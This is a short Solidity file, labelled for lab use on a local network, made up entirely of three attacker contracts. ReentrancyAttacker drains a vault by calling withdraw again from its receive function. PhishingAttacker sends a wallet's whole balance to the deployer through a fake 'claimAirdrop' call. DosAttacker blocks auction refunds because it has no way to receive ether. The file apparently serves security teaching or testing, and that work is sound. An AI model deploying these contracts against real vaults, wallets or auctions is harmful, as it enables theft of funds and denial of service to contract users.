// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

// LAB ONLY: attacker contracts for the local network
interface IVault {
    function deposit() external payable;
    function withdraw() external;
}

interface IWallet {
    function transfer(address payable to, uint256 amount) external;
}

interface IAuction {
    function bid() external payable;
}

contract ReentrancyAttacker {
    IVault public immutable vault;
    address public immutable owner;
    uint256 private unit;

    constructor(IVault _vault) {
        vault = _vault;
        owner = msg.sender;
    }

    function attack() external payable {
        unit = msg.value;
        vault.deposit{value: msg.value}();
        vault.withdraw();
    }

    receive() external payable {
        if (address(vault).balance >= unit) vault.withdraw();
    }
}

/// @dev Simulates a malicious "free airdrop" contract that the wallet owner is tricked into calling
contract PhishingAttacker {
    IWallet public immutable wallet;
    address payable public immutable thief;

    constructor(IWallet _wallet) {
        wallet = _wallet;
        thief = payable(msg.sender);
    }

    function claimAirdrop() external {
        wallet.transfer(thief, address(wallet).balance);
    }
}

/// @dev Has no receive()/fallback, so every ETH refund to it fails
contract DosAttacker {
    function attack(IAuction auction) external payable {
        auction.bid{value: msg.value}();
    }
}
